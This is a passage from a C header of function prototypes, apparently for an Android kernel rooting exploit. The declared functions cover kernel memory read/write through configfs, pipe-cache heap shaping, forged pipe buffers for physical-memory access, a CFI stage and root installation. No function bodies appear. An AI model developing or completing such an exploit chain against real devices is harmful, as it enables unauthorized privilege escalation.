void app_publish_p0_dirty(void);
int select_slide_payload_slot(uintptr_t offset);
int select_slide_payload_index(size_t index);
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
int app_trigger_fops_slide_route(void);
#endif
#endif

ssize_t configfs_write_once(
    int fd, uintptr_t target, const void *data, size_t len);
ssize_t configfs_read_once(int fd, uintptr_t target, void *data, size_t len);
int is_direct_ptr(uintptr_t value);
uint64_t kernel_read64(int fd, uintptr_t target);
ssize_t kernel_write_data(
    int fd, uintptr_t target, const void *data, size_t len);
ssize_t kernel_read_data(int fd, uintptr_t target, void *data, size_t len);
int repair_fake_fops_llseek(int fd);
int restore_slide_boot_id(int fd);
int install_child_root(int fd);
int try_cfi_stage(void);

void init_ctx(struct mm_ctx *ctx, size_t cnt);
void resize_pipe_slots(int pipefd[2], size_t slots);
void make_pipe_object(int pipefd[2]);
void alloc_pipe_object(int pipefd[2]);
void free_pipe_object(int pipefd[2]);
void shape_pipe_cache_once(void);
void shape_pipe_cache(void);
uintptr_t prepare_pipe_buffer_page_child(void);
uintptr_t prepare_pipe_buffer_page(void);
void reset_pipe_attempt(void);
uintptr_t direct_to_page(uintptr_t addr);
uintptr_t direct_to_head_page(int fd, uintptr_t addr);
uintptr_t page_to_direct(uintptr_t page);
uintptr_t pipe_buf_ops_addr(void);
int pipe_cache_matches(uint64_t slab_cache);
int pipe_reclaim_cache_gate(int fd);
int read_pipe_slab(int fd, uintptr_t base, unsigned char *slab);
int find_pipe_buffer(int fd, uintptr_t base);
int pipe_phys_read(
    int fd, int pipefd[2], uintptr_t buf_addr, uintptr_t direct_addr,
    void *out, size_t len);
int pipe_phys_write(
    int fd, int pipefd[2], uintptr_t buf_addr, uintptr_t direct_addr,
    const void *data, size_t len);
void forge_pipe_buffers_on_page(
    int fd, uintptr_t base, uintptr_t direct_addr, size_t len, int for_write);
int pipe_phys_read_data(int fd, uintptr_t direct_addr, void *out, size_t len);
int pipe_phys_write_data(
    int fd, uintptr_t direct_addr, const void *data, size_t len);
uint64_t pipe_read64(int fd, uintptr_t direct_addr);
int pipe_write64(int fd, uintptr_t direct_addr, uint64_t value);
int install_pipe_physrw(int fd);
int run_pipe_reclaim_diagnostic(int fd);
int run_pipe_reclaim_readonly_proof(int fd);
#if RMG_DIAG_PIPE_RECLAIM_TRACE
int run_pipe_reclaim_physrw_diagnostic(int fd);
#endif
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
int prepare_p0_pipe_oracle(void);
int expand_p0_pipe_oracle(void);
int verify_p0_pipe_oracle_gate(void);
uintptr_t scan_p0_pipe_oracle(void);
int restore_p0_oracle_pages(int fd);
int run_p0_pipe_oracle_diagnostic(int fd);
#endif

int install_android_root(int fd);

#endif
